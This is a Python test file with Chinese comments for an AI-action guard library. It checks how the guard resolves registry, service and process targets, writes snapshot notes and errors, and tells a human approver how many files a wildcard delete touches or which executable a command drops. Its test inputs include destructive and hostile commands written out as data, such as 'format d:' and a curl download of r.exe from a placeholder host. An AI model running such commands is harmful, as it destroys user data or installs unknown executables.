"""P11 回归：guard.py 剩余分支补测（纯逻辑，不依赖真机）。

覆盖 P10 报告列出的 guard.py 25 行未覆盖分支：

1. 目标解析兜底：`_registry_key` / `_service_name` / `_process_targets` 在
   command 里读不到对象时，退回 target / paths（68-71、80-84、97）。
2. 未配置 backup 时的早退：`_file_backups` / `_generic_snapshot` 必须直接返回空，
   不能因为"没有备份目录"而抛错或静默当成已备份（359、382）。
3. 采不到对象的降级说明：注册表键 / 服务名 / 进程目标解析为空时，必须留一条
   可追溯的 note（registry_no_key / service_no_name / process_no_target），
   而不是"批准即执行、审计里什么都没有"（403、408、414）。
4. 未归类的通用快照类型（FORMAT / SHELL 等非 REGISTRY/SERVICE/PROCESS 分支）
   落 `action` note（415）；快照采集自身抛错时必须降级成 `snapshot_error`，
   连 note 都写不进去才放弃执行留痕（416-421）。
5. 确认文案的影响面披露：通配符合计影响数量与示例（434-436）、落地可执行文件
   目标（448）——这两项是人工批准时唯一能看到的"要动多少东西"。
"""
import json
import subprocess

import pytest

from ai_action_guard.backup import BackupManager
from ai_action_guard.guard import (
    Guard,
    _process_targets,
    _registry_key,
    _service_name,
)
from ai_action_guard.models import (
    Action,
    ActionType,
    Decision,
    GuardDecision,
    RiskLevel,
)


def _note(path):
    with open(path, encoding="utf-8") as f:
        return json.load(f)


@pytest.fixture
def guard(tmp_path):
    """带备份目录的 Guard：让通用快照真的写盘。"""
    return Guard(backup_dir=str(tmp_path / "bk"))


# ---------------------------------------------------------------------------
# 1. 目标解析兜底
# ---------------------------------------------------------------------------

def test_registry_key_falls_back_to_target_and_paths():
    """command 里没有键名时，target / paths 是唯一线索，必须能解析出来。"""
    assert _registry_key(Action(type=ActionType.REGISTRY,
                                target=r"HKCU\Software\Run")) == r"HKCU\Software\Run"
    assert _registry_key(Action(type=ActionType.REGISTRY,
                                paths=[r"HKLM\SOFTWARE\Microsoft"])) == r"HKLM\SOFTWARE\Microsoft"
    # 三条线索都拿不到完整键名：返回空串，交给调用方降级成 note
    assert _registry_key(Action(type=ActionType.REGISTRY, command="reg query",
                                target="not-a-key")) == ""


def test_service_name_falls_back_to_target_and_paths():
    """`net stop` 后面没写服务名时，target / paths 必须能兜住。"""
    assert _service_name(Action(type=ActionType.SERVICE, command="net stop",
                                target="Spooler")) == "Spooler"
    assert _service_name(Action(type=ActionType.SERVICE, command="net stop",
                                paths=["Wuauserv"])) == "Wuauserv"
    # 带空格、以斜杠开头的串不是合法服务名（那是命令开关），不能当目标塞进快照
    assert _service_name(Action(type=ActionType.SERVICE, command="net stop",
                                target="/bad name")) == ""


def test_process_targets_falls_back_to_target():
    """taskkill 命令里只有开关没有进程名时，退回 target。"""
    assert _process_targets(Action(type=ActionType.PROCESS_KILL,
                                   command="taskkill /f",
                                   target="explorer")) == ["explorer"]
    assert _process_targets(Action(type=ActionType.PROCESS_KILL,
                                   command="taskkill /f")) == []


# ---------------------------------------------------------------------------
# 2. 未配置备份目录时的早退
# ---------------------------------------------------------------------------

def test_backups_and_snapshot_noop_without_backup_dir(tmp_path):
    """默认 Guard 没有 backup：两条备份链路都必须空手返回，不能抛错。"""
    g = Guard()
    assert g._file_backups(Action(type=ActionType.FILE_DELETE,
                                  paths=[str(tmp_path / "a.txt")])) == []
    assert g._generic_snapshot(Action(type=ActionType.SHELL, command="echo hi"),
                               RiskLevel.HIGH) == []


# ---------------------------------------------------------------------------
# 3. 采不到对象时的降级说明
# ---------------------------------------------------------------------------

def test_registry_without_key_writes_note(guard):
    arts = guard._generic_snapshot(
        Action(type=ActionType.REGISTRY, command="reg add /v X"), RiskLevel.HIGH)
    assert len(arts) == 1
    data = _note(arts[0])
    assert data["kind"] == "registry_no_key"
    assert data["action_type"] == "registry"


def test_service_without_name_writes_note(guard):
    arts = guard._generic_snapshot(
        Action(type=ActionType.SERVICE, command="net stop", target=""), RiskLevel.HIGH)
    assert len(arts) == 1
    assert _note(arts[0])["kind"] == "service_no_name"


def test_process_without_target_writes_note(guard):
    arts = guard._generic_snapshot(
        Action(type=ActionType.PROCESS_KILL, command="taskkill /f"), RiskLevel.HIGH)
    assert len(arts) == 1
    assert _note(arts[0])["kind"] == "process_no_target"


# ---------------------------------------------------------------------------
# 4. 未归类类型与快照自身失败
# ---------------------------------------------------------------------------

def test_unclassified_generic_type_writes_action_note(guard):
    """SHELL / FORMAT 之类无具体采集对象，也要落一条 action note 说明动过什么。"""
    arts = guard._generic_snapshot(
        Action(type=ActionType.SHELL, command="echo hi", target="echo"), RiskLevel.MEDIUM)
    assert len(arts) == 1
    data = _note(arts[0])
    assert data["kind"] == "action"
    assert data["risk"] == "medium"


def test_snapshot_error_falls_back_to_error_note(guard, monkeypatch):
    """采集抛错（磁盘满/权限）不得阻断执行，但必须换成 snapshot_error 留痕。"""
    calls = []

    def boom(self, kind, payload):
        calls.append(kind)
        if len(calls) == 1:
            raise RuntimeError("no space left")
        return "note://snapshot_error"

    monkeypatch.setattr(BackupManager, "write_snapshot_note", boom)
    arts = guard._generic_snapshot(
        Action(type=ActionType.FORMAT, command="format d:"), RiskLevel.HIGH)
    assert arts == ["note://snapshot_error"]
    assert calls == ["action", "snapshot_error"]


def test_snapshot_error_with_broken_note_returns_empty(guard, monkeypatch):
    """连失败说明都写不进去（磁盘级故障）时放弃留痕，绝不能把异常抛给执行链路。"""
    def boom(self, kind, payload):
        raise RuntimeError("disk gone")

    monkeypatch.setattr(BackupManager, "write_snapshot_note", boom)
    assert guard._generic_snapshot(
        Action(type=ActionType.FORMAT, command="format d:"), RiskLevel.HIGH) == []


# ---------------------------------------------------------------------------
# 5. 确认文案的影响面披露
# ---------------------------------------------------------------------------

def test_describe_reports_wildcard_scope():
    """人工确认卡片必须写明"合计影响多少个文件"，否则等于盲签。"""
    g = Guard()
    action = Action(type=ActionType.FILE_DELETE, paths=["D:/tmp/*.log"])
    decision = GuardDecision(Decision.CONFIRM, RiskLevel.HIGH,
                             wildcard_count=3,
                             wildcard_samples=["a.log", "b.log"])
    msg = g._describe(action, decision)
    assert "将影响 3 个文件" in msg
    assert "示例: a.log、b.log" in msg

    # 只拿到数量、拿不到示例时不能凭空编造示例
    bare = g._describe(action, GuardDecision(Decision.CONFIRM, RiskLevel.HIGH,
                                             wildcard_count=7))
    assert "将影响 7 个文件" in bare
    assert "示例" not in bare


def test_describe_reports_drop_file():
    """命令要落地可执行文件时，确认文案必须点名文件。"""
    g = Guard()
    action = Action(type=ActionType.SHELL, command="curl -o r.exe http://x/r.exe",
                    metadata={"drop_file": "r.exe"})
    msg = g._describe(action, GuardDecision(Decision.CONFIRM, RiskLevel.MEDIUM))
    assert "将落地可执行文件: r.exe" in msg
